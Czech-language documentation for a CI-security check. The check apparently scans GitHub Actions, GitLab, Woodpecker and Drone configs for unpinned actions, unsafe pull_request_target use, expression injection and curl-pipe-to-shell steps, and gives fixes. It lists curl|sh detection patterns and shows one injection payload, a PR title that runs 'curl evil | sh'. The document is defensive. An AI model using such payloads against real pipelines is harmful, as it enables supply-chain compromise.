# ci-security – Rizikové nastavení CI workflow

**Kategorie:** Bezpečnost · **Severity:** MEDIUM (některé nálezy HIGH) · **Automatická oprava:** jen připnutí akcí

## Co kontrola hledá

Projde `.github/workflows/*.yml`, `.forgejo/workflows/*.yml`, `.gitea/workflows/*.yml`, `.gitlab-ci.yml`, `.woodpecker.yml` / `.woodpecker/` a `.drone.yml` (jen čte přes `yaml.safe_load`, nic z nich nespouští ani nestahuje).

Jsi-li na jiné větvi než výchozí, projde i workflow GitHub Actions, Forgejo a Gitea z výchozí větve (přednostně z remote, např. `origin/main`), která se od pracovního stromu liší: události `pull_request_target`, `workflow_run`, `issue_comment` a `schedule` spouštějí workflow v podobě z výchozí větve, takže riziko tam platí, i když ho tvoje větev už opravila. Takový nález začíná „na výchozí větvi main:“ a automatická oprava se k němu nenabízí. Soubory se čtou z gitu (`git ls-tree`, `git cat-file`), nic se nepřepíná.

GitHub Actions, Forgejo a Gitea:

- **Akce nepřipnutá na commit SHA** – `uses: owner/action@v4` místo `@<40 hex>`. Závažnost podle vlastníka akce a podle toho, na co ref ukazuje:

  | | tag verze (`@v4`, `@v1.2.3`, `@v2.0.0-rc.1`, zkrácené SHA) | větev (`@master`, `@main`, `@stable`, cokoli, co není verze) |
  |---|---|---|
  | GitHub (`actions/…`, `github/…`) | low | medium |
  | třetí strana | medium; **high** ve workflow, které pracuje s tajemstvími | medium; **high** ve workflow, které pracuje s tajemstvími |

  Větev se mění s každým pushem do repa akce, bez vydání a bez toho, aby šlo zpětně zjistit, jaký kód běžel – proto je vážnější než tag. High je ale vyhrazené pro případ, kdy cizí kód dostane tajemství (nebo `secrets: inherit` u volaného workflow); větev třetí strany bez tajemství (např. doporučené `dtolnay/rust-toolchain@master`) je medium jako tag. Vážnost větve ukazuje zpráva („master je větev, ne verze“), pořadí (větve jsou mezi nepřipnutými akcemi workflow první) a data nálezu: `owner` (`first-party` / `third-party`) a `ref_type` (`version` / `branch`). Klíč nálezu se se závažností nemění, výjimky v allowlistu dál platí. Lokální akce (`./…`) a vlastníci z `[ci] trusted_action_owners` se nehlásí.
- **Volaný (reusable) workflow nepřipnutý na SHA** – `jobs.<id>.uses: owner/repo/.github/workflows/x.yml@v1`. Stejná pravidla jako u akcí; **high**, pokud mu job předává tajemství (`secrets: inherit`).
- **`pull_request_target` s checkoutem kódu z PR** (`ref: ${{ github.event.pull_request.head.sha }}`) – high. Totéž u `issue_comment`: tam se hlava PR zjišťuje v jiném kroku, takže stačí checkout s jakýmkoli výrazem v `ref:` (`${{ steps.pr.outputs.head_sha }}`), `refs/pull/…` nebo `gh pr checkout`.
- **Injekce výrazu do `run:`** z polí, která ovládá autor PR nebo issue (`github.event.issue.title`, `…pull_request.title`, `github.head_ref`, `…comment.body` …) – high.
- **Široká oprávnění tokenu** – `permissions: write-all`, nebo chybějící `permissions` u workflow spouštěného cizími PR (`pull_request_target`, `workflow_run`, `issue_comment`) – medium.
- **Tajemství vypisovaná do logu** – `echo ${{ secrets.X }}`, nebo `set -x` v kroku, který pracuje s tajemstvím – medium.
- **`secrets: inherit` u volaného workflow z cizího repa** – volaný workflow dostane všechna tajemství repa – medium. Lokální `./.github/workflows/…` se nehlásí.
- **`curl … | sh` v kroku `run:`** – stažený skript se spustí bez kontroly – medium. Počítají se i podoby `sh -c "$(curl …)"`, `bash <(curl …)`, `curl … | python3 -` (Python jen se skriptem ze vstupu, ne `| python3 -c '…'` ani `| python3 -m json.tool`) a příkaz rozdělený na víc řádků zpětným lomítkem. Text v uvozovkách za `echo`/`printf` (`echo "curl … | sh je špatně"`) se nehodnotí; substituce příkazu v dvojitých uvozovkách (`echo "$(curl … | sh)"`, `` echo "`…`" ``) shell spustí, ta se hodnotí.
- **Nedůvěryhodný vstup v `GITHUB_ENV`, `GITHUB_PATH` nebo `GITHUB_OUTPUT`** – krok zapisuje proměnnou, jejíž hodnotu ovládá autor PR nebo issue (`env: BRANCH: ${{ github.head_ref }}` → `echo "B=$BRANCH" >> $GITHUB_ENV`). Proměnná může být z `env:` kroku, jobu i celého workflow; zápis přes `>>`, `| tee -a "$GITHUB_ENV"`, blokem `{ …; } >> "$GITHUB_ENV"` i přes heredoc (`cat >> "$GITHUB_ENV" <<EOF`). High u `GITHUB_ENV`/`GITHUB_PATH` ve workflow spouštěném cizím obsahem (`pull_request_target`, `workflow_run`, `issue_comment` …), jinak medium.
- **Checkout bez `persist-credentials: false`** ve workflow, které běží nad cizím kódem (`pull_request_target`, `workflow_run`, `issue_comment` – medium) nebo v jobu, který nahrává artefakty (`upload-artifact` – low). Token zůstane v `.git/config` a může odejít s artefaktem.
- **Image bez digestu** v `container:`, `services:` a `uses: docker://…` – low s tagem, medium bez tagu nebo s `:latest`. Image zadaný výrazem `${{ }}` se nehodnotí.
- **`workflow_run` stahuje artefakty bez ověření původu** (`actions/download-artifact`, `gh run download` …) a nikde nekontroluje `github.event.workflow_run.head_repository` – medium.
- **`dependabot.yml` bez ekosystému `github-actions`** – Dependabot je nastavený, ale akce ve workflow neaktualizuje – low. Bez Dependabotu hlásí `dependency-bot-missing`.
- **`self-hosted` runner ve veřejném repu** (GitHub) – high.

**GitLab CI** (`.gitlab-ci.yml` a soubory z lokálních `include:`, i se zástupnými znaky):

- **Image bez pevného tagu** (`image:`, `services:` globálně, v `default:` i v jobech) – medium bez tagu nebo s `:latest`, low s tagem bez digestu. Image s proměnnou (`$IMAGE`) se nehodnotí.
- **Nepřipnutý `include:`** – `project:` bez `ref:` (medium) nebo s `ref:` na větev či tag (low), `remote:` / URL (medium), `component:` bez verze nebo s `@~latest` (medium). `local:` a `template:` (šablony GitLabu) se nehlásí.
- **Tajemství vypisovaná do logu** – `echo $DEPLOY_TOKEN` u proměnné, jejíž název vypadá jako tajemství (`TOKEN`, `SECRET`, `PASSWORD`, `API_KEY` …); `| docker login --password-stdin` ani `> soubor` se nepočítá – medium.
- **`curl … | sh`** ve `script:`, `before_script:` a `after_script:` (stejné podoby jako u GitHubu) – medium. Značka `!reference [.job, script]` se čte jako odkaz a nebrání kontrole zbytku souboru.
- **Proměnné ovládané autorem MR nebo commitu** (`CI_MERGE_REQUEST_TITLE`, `CI_MERGE_REQUEST_DESCRIPTION`, `CI_COMMIT_MESSAGE`, `CI_COMMIT_TITLE`, `CI_COMMIT_REF_NAME` …) vložené do skriptu bez uvozovek – medium; v `eval` nebo `sh -c` i s uvozovkami – high. Uvnitř testu `[[ … ]]` bashe (`if [[ $CI_COMMIT_BRANCH == "main" ]]`) se proměnná nedělí na slova ani nerozbaluje, uvozovky tam nejsou potřeba a nehlásí se – jen když test stojí na místě příkazu a neobsahuje aritmetiku (`-eq`, `-lt`…, `$((…))`), `-v`/`-R`, substituci příkazu (`$(…)`, `` `…` ``) ani rozšířené `${…}`. Jednoduchá závorka `[ $VAR = x ]`, `echo [[ $VAR ]]` nebo proměnná za testem (`[[ … ]] && eval $VAR`) se hlásí dál. Substituce příkazu v dvojitých uvozovkách začíná novou příkazovou řádku: `"$(git log $CI_COMMIT_BRANCH)"` proměnnou rozdělí na slova a hlásí se, `"$(git log "$CI_COMMIT_BRANCH")"` ne (stejně u `` "`…`" ``). Nepřímé `${!CI_COMMIT_BRANCH}` vezme obsah proměnné jako název jiné proměnné a index pole (`a[$(příkaz)]`) vyhodnotí jako kód – hlásí se i v uvozovkách jako high.

**Woodpecker** (`.woodpecker.yml`, `.woodpecker/*.yml`) a **Drone** (`.drone.yml`, i více pipeline v jednom souboru):

- **Nepřipnuté image a pluginy** v krocích a službách – medium bez tagu nebo s `:latest`, low s tagem; plugin, který dostává tajemství (`from_secret`), je medium i s tagem.
- **`privileged: true`** – kontejner má plný přístup k runneru – high.
- **`curl … | sh`** v `commands:` – medium.

**Známé zranitelné nebo kompromitované verze akcí** (např. `tj-actions/changed-files@v45`) hlásí `deps-vulnerable` podle OSV.dev (ekosystém GitHub Actions) – je potřeba síť.

Workflow a konfigurace GitLab CI, Woodpecker a Drone, které nejsou platný YAML, se ohlásí jako `scan-incomplete` se seznamem souborů – kontrola jejich obsah neviděla.

## Proč to vadí

Tag akce (`@v4`) může autor akce – nebo útočník, který převezme jeho účet – kdykoli přesunout na jiný kód, a ten pak běží s přístupem k tvým tajemstvím (případ `tj-actions/changed-files`, 2025). `pull_request_target` běží s právy repa, takže checkout kódu z cizího PR mu tato práva předá. Výraz `${{ … }}` v `run:` se vloží do shellu dřív, než se spustí – název PR `"; curl evil | sh #` se tak vykoná. Self-hosted runner ve veřejném repu nechá cizí PR spustit kód na tvém stroji.

## Co udělá léčba

1. V opravné větvi připne akce v `uses:` na commit SHA zjištěné přes API GitHubu; původní tag nechá v komentáři (`# v4`).
2. Akci, jejíž SHA zjistit nejde (bez sítě, neznámý tag), nechá beze změny a řekne to v náhledu.

## Co zbývá na tobě

1. Ostatní pravidla (oprávnění tokenu, injekce výrazů do `run:`, `pull_request_target`…) oprav podle postupu níže.

## Postup

1. **Připni akce na SHA** s tagem v komentáři: `uses: actions/checkout@08eba0b27e820071cde6df949e0beb9ba4906955 # v4`. Léčba to udělá sama, pokud SHA zjistí přes API GitHubu (náhled diffu, commit do větve oprav). Aktualizace pak hlídá Dependabot / Renovate.
2. **`pull_request_target`:** nedělej checkout kódu z PR; pokud ho potřebuješ, použij `pull_request` (bez tajemství) a výsledek předej přes artefakt.
3. **Injekce:** předej hodnotu přes proměnnou prostředí a v shellu ji uvozovej:

   ```yaml
   - env:
       TITLE: ${{ github.event.pull_request.title }}
     run: echo "$TITLE"
   ```

4. **Oprávnění:** na začátek workflow `permissions: contents: read` a jobům přidávej jen to, co potřebují.
5. **Tajemství v logu:** nevypisuj je (`echo`), `set -x` vypni před prací s tajemstvím (`set +x`).
6. **Volané workflow:** připni je na SHA stejně jako akce a místo `secrets: inherit` předej jen tajemství, která volaný workflow potřebuje (`secrets: { TOKEN: ${{ secrets.TOKEN }} }`).
7. **`curl | sh`:** stáhni skript do souboru, ověř kontrolní součet (`sha256sum -c`) a teprve pak spusť – nebo použij připnutou akci.
8. **`GITHUB_ENV` / `GITHUB_PATH`:** nezapisuj do nich hodnoty od autora PR. Potřebuješ-li je, ověř je (`[[ "$BRANCH" =~ ^[A-Za-z0-9._/-]+$ ]]`) a do `GITHUB_OUTPUT` zapisuj jen ověřené hodnoty.
9. **`persist-credentials: false`** přidej do `with:` u `actions/checkout`, kdykoli job nahrává artefakty nebo běží nad cizím kódem.
10. **Image:** připni na digest, např. `image: postgres:16@sha256:…` (digest zjistíš přes `docker buildx imagetools inspect postgres:16`).
11. **`workflow_run`:** zpracovávej artefakty jen z vlastního repa (`if: github.event.workflow_run.head_repository.full_name == github.repository`) a jejich obsah ber jako nedůvěryhodný vstup.
12. **Dependabot:** do `.github/dependabot.yml` přidej `- package-ecosystem: github-actions` s `directory: /`.
13. **GitLab:** image připni na digest (`image: python:3.12@sha256:…`), `include: project:` na commit (`ref: <sha>`), komponentu na verzi (`@1.2.3`) a `remote:` nahraď vlastní kopií v repu (`local:`). Proměnné od autora MR dávej do dvojitých uvozovek (`git commit -m "$CI_COMMIT_TITLE"`) a nikdy do `eval`. Tajemství označ v nastavení CI/CD jako *Masked* a nevypisuj je.
14. **Woodpecker / Drone:** image a pluginy připni na digest, `privileged: true` nech jen u důvěryhodných pipeline (u Woodpeckeru jen pro pluginy z `WOODPECKER_PLUGINS_PRIVILEGED`) a nespouštěj je u cizích PR.
15. **Self-hosted runner:** ve veřejném repu ho nepoužívej, nebo vyžaduj schválení běhů z forků (Settings → Actions → *Require approval for all outside collaborators*).
